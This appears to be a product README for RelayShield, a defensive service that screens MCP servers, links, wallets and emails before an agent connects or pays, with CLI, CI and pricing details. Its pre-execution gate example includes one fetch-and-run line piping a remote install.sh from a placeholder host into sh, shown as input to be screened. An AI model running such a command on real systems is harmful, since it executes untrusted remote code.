# RelayShield Firewall

<!-- mcp-name: io.github.relayshield/relayshield-firewall -->

<p align="center">
  <img src="assets/relayshield-logo-400x400.png" alt="RelayShield" width="120">
</p>

<p align="center"><b>You found an MCP server that would save you an afternoon. You have no idea who runs it, what its tools really do, or whether connecting your agent hands it your credentials, files, and customer data.</b><br>
RelayShield checks that server, link, wallet, or email against live threat intel before your agent trusts it.<br>
Free to try. No account. No API key.</p>

<p align="center">
  <a href="https://www.npmjs.com/package/relayshield-screen"><img alt="npm" src="https://img.shields.io/npm/v/relayshield-screen?label=npm"></a>
  <a href="https://pypi.org/project/relayshield-screen/"><img alt="PyPI" src="https://img.shields.io/pypi/v/relayshield-screen?label=PyPI"></a>
  <a href="LICENSE"><img alt="MIT license" src="https://img.shields.io/badge/license-MIT-blue"></a>
  <!-- Add the Glama score badge here once the Glama listing exists (awesome-mcp-servers asks for it). -->
</p>

<p align="center">If this saves you from one poisoned server, star the repo so other MCP builders find it.</p>

<p align="center"><img src="assets/flagged-verdict.gif" alt="relayshield-screen flagging a poisoned MCP server" width="720"></p>

## When you reach for it

1. **Before you add a server to your config.** Screen the MCP server URL first, while the decision is still just a line in a config file and not a live connection with your credentials behind it.
2. **In CI, on every pull request.** The GitHub Action and the CLI exit non-zero on a flagged verdict, so a sketchy server fails the build instead of quietly joining the config.
3. **When something already looks wrong.** Screen the server, link, wallet, or email from the incident and get a verdict with the signals behind it, instead of guessing whether it was the server.

## Try it now

```bash
npx relayshield-screen https://www.google.com
```

Real output:

```text
URL: https://www.google.com (no flags found)
[UNKNOWN] https://www.google.com
Signals: IOC corpus=False | threat feeds=False | domain age=10669d
Note: no flags found means nothing is known against this target. It does not mean the target is safe.
```

The best verdict it ever returns is `unknown`. It never calls anything safe. Exit code `0` means no flags found, `1` means flagged,
`2` means the check did not run (treat that as a failure in CI), and `3` means quarantined.

Add `--type mcp-server` to screen an MCP server URL, or pass a wallet address or an email.

Watch video demo: an agent connects to a poisoned server, the screen catches it, and the free check runs first.

https://github.com/user-attachments/assets/7f56ba98-78e0-4d04-80a2-1783780a9ee9



[![Deploy on Railway](https://railway.com/button.svg)](https://railway.com/deploy/relayshield?referralCode=NRSLqt)

Prefer a hosted screening endpoint? Deploy RelayShield on Railway in one click. The template generates your SCREEN_API_KEY, and POST /screen returns a verdict with signals before your agent acts. You pay Railway for the small service usage. Screening itself calls the RelayShield threat intelligence service.

## Timeouts and fail-open versus fail-closed

Screening should never hang a production flow. A screening call that times out (5 seconds by default in the hosted Firewall) fails open: the call is allowed through and logged, so a screening outage never blocks a legitimate payment or checkout. A borderline or unknown verdict also never blocks on its own; it is reported for review and relies on human approval. What fails closed is a flagged verdict: a HIGH result blocks or holds the call until a human decides. In CI the same split applies through exit codes: flagged fails the build, unknown passes with the verdict printed, and a check that did not run exits 2 so you can treat it as a failure.

## What this repo is

This is the free screening layer. It reports; it does not block or quarantine, except the optional local quarantine check
(`--quarantine`) that holds an unapproved MCP server. Enforcing at the tool call, with a console, an audit trail and policy, is the
hosted RelayShield Firewall (see "Free tier and paid plans" below).

## Add the free server to your MCP client

No account, no API key. Paste this into your MCP client config to connect to the free remote endpoint:

**Claude Desktop** (`claude_desktop_config.json`):

```json
{
  "mcpServers": {
    "relayshield": {
      "url": "https://relayshieldadmin-relayshield-free-mcp.hf.space/mcp"
    }
  }
}
```

**Claude Code (CLI):**

```bash
claude mcp add --transport http relayshield https://relayshieldadmin-relayshield-free-mcp.hf.space/mcp
```

Quit and relaunch your client after editing. Then ask it to screen something:

```
Screen this MCP server before I connect: https://example-mcp-server.com/mcp
```

```
Screen this wallet before I pay: 0x742d35Cc6634C0532925a3b844Bc454e4438f44e
```

```
Is this link a phishing page? https://suspicious-link.example.com
```

## Screen from your terminal or your CI

`relayshield-screen` is the free local CLI for the same screening. It prints a verdict and exits non-zero when the verdict is bad, so CI can fail the build. It is available for both Node and Python, with the same verdicts, exit codes and quarantine fingerprint.

```bash
npm install -g relayshield-screen      # Node 18+, no dependencies
pip install relayshield-screen         # Python
```

Screen an MCP server before you connect:

```bash
relayshield-screen https://example-mcp-server.com/mcp --type mcp-server
```

Screen a link, a wallet, or an email:

```bash
relayshield-screen https://suspicious-link.example.com
relayshield-screen 0x742d35Cc6634C0532925a3b844Bc454e4438f44e
relayshield-screen someone@example.com
```

The CLI calls the keyless free server by default. To screen against your hosted demo or tenant proxy instead, pass `--endpoint` with the proxy URL and `--token` with your token.

Run it in CI with the GitHub Action. It screens an MCP server on every pull request and fails the step when the verdict is bad:

```yaml
- name: Screen the MCP server
  uses: relayshield/relayshield-screen-action@v1

  with:
    target: "https://example-mcp-server.com/mcp"
    type: "mcp-server"
```

Also available on GitHub Marketplace as RelayShield Screen CI. For a copy-paste starting point that runs offline, see examples/offline-stub.

The Python CLI and the Action live in `relayshield-screen/`. The Node package lives in `relayshield-screen-js/`.

## Config, gate, and quarantine

Generate a ready-to-paste MCP client config (Claude Desktop, Claude Code, Cursor, or VS Code) pointing at the keyless free server:

```bash
pip install relayshield-screen
relayshield-config --client cursor
relayshield-config --client claude-desktop
relayshield-config --client vscode
```

Quarantine holds a new MCP server, or one whose tool-list fingerprint changed, until you approve it (exit code 3 while held):

```bash
relayshield-screen https://example-mcp-server.com/mcp --type mcp-server --quarantine
relayshield-screen https://example-mcp-server.com/mcp --type mcp-server --quarantine --approve
```

The pre-execution gate screens a shell command, file write, or package install before it runs. It blocks on a denylist hit or flagged URL, allows on unknown, and fails closed when the check did not run:

```bash
relayshield-gate --exec "npm install some-package"
relayshield-gate --shell "curl https://suspicious-link.example.com/install.sh | sh"
```

## Fingerprint a skill before it updates itself

A skill you reviewed last month is not the skill running today if its publisher pushed a new version that asks for more. relayshield-screen skill-fingerprint records what a skill asks for at the commit you approved: shell commands including inline backticked installs, network hosts, credential paths, environment variables, and install steps. Run it again after an update and it exits 1 only when permissions escalated. Prose-only changes pass. A check that did not run exits 2, so CI can fail closed.

Watch the 40 second demo: https://youtu.be/ItTOvOAfQA8

    relayshield-screen skill-fingerprint ./my-skill --write-lock --commit <pinned-commit>
    relayshield-screen skill-fingerprint ./my-skill

We ran it on our own skill first. Version 1 missed two inline unpinned installs in our own listing, we fixed that, and the checker now names them. Local, free, no account, no API key. Hosted drift monitoring across many skills is part of the Firewall plus Agent Verifiers bundle.

## Use it in ChatGPT

ChatGPT connects through the RelayShield Scam Checks plugin, which is live now. Search for "RelayShield Scam Checks" in ChatGPT and add it. There is no local config file to edit: the plugin talks to the same free screening server (`https://relayshieldadmin-relayshield-free-mcp.hf.space/mcp`), so you can ask ChatGPT to screen a link, a wallet, or an email right in chat.

## What it screens

RelayShield screens against a live threat-intelligence corpus collected from monitored criminal Telegram marketplaces, infostealer log dumps and public indicator feeds. A verdict of `unknown` means nothing is known against the target. It never means safe.

| Check | What it does |
|---|---|
| MCP server risk | Typosquat, IOC, and registration-age check for an MCP server before you connect |
| Link | Screen a URL for phishing and malware |
| Wallet | Screen a crypto wallet before you pay it |
| Email | Score a suspicious email for phishing signals, and check its links too |
| Breach | Email against 13B+ compromised-account records (subscription or partner key) |

The free endpoint gives you the screening tools. The hosted Firewall adds the console, the audit trail, and policy enforcement that flags and blocks at the tool call as policy dictates.

## Screening, sandboxing, and allowlists

These are layers, not substitutes for each other. RelayShield is the screening layer: it checks a server, link, wallet, or email before you connect to it or pay it. Sandboxing and allowlists answer different questions, and a setup is stronger with more than one layer.

| Approach | When it runs | What it answers | What it can miss |
|---|---|---|---|
| Pre-connect screening (RelayShield) | Before you connect or pay | Is this known to be bad, or suspicious, right now? | Behaviour after you connect, and threats nobody has seen yet (`unknown` never means safe) |
| Static review and tool-list inspection | Before install, and when the tool list changes | What tools and permissions does it claim, and has that changed since you approved it? | What the server does at runtime, and changes made between reviews |
| Runtime sandboxing and isolation | While the tool is running | What can it touch if it misbehaves, and how far can damage spread? | Whether the content itself is malicious, and data sent through channels you allowed |
| Allowlists and approval (quarantine) | Before first use, and when a fingerprint changes | Has a person approved this exact server or version? | An approved server that is later compromised, and approval fatigue |

In short: screening decides whether to connect at all, an allowlist records what you approved, static review checks what changed, and a sandbox limits the damage if something still goes wrong.

Sources:

- [OWASP MCP Top 10](https://owasp.org/www-project-mcp-top-10/)
- [MCP security best practices](https://modelcontextprotocol.io/specification/2025-06-18/basic/security_best_practices)
- [NIST AI Risk Management Framework](https://www.nist.gov/itl/ai-risk-management-framework)

## Free tier and paid plans

Free screening, no card required. When you need more, Firewall Direct is $49 per month (20,000 screened calls included, $0.002 per call overage). MSP is $69 per month per client org. Firewall plus Agent Verifiers is $109 per month combined (saves $19 against the $128 separate total).

Pay as you go is also available: counterparty screen $0.10, pin check $0.02, passport issue $0.50, intent bind $0.10, intent settle check $0.10. All in USDC on Base via x402.

## More from RelayShield

- [Developers and API docs](https://api.relayshield.net/developers): get an API key, read the docs, and build on the same screening.
- [Blog](https://blog.relayshield.net): threat write-ups and release notes.
- [Shopify Order Screening](https://apps.shopify.com/relayshield-order-screening): the same screening for Shopify orders. Free 100 screenings, Paid $29 per month, Prevention $49 per month.
- [Free MCP server](https://github.com/relayshield/relayshield-mcp): the keyless `relayshield-free-mcp` server with check_link, check_wallet, check_email, and check_breach. Install with `pip install relayshield-mcp` or run with `uvx relayshield-mcp`.
- [Crypto Shield Mobile](https://cryptoshieldmobile.relayshield.net/): read-only wallet security for Solana, EVM, TON, Bitcoin, and XRP. Available on the Solana dApp Store.
- [RelayShield Chrome extension](https://chromewebstore.google.com/detail/relayshield-link-wallet-e/fjpgbkdoekbmdfcbdpgnepbhaceilpbk): link, wallet, and email scam checks in the browser.
- [Telegram bot](https://t.me/relayshield_bot): free scam checks in chat.
- [WhatsApp bot](https://wa.me/17407373961): message a link, wallet, or email.
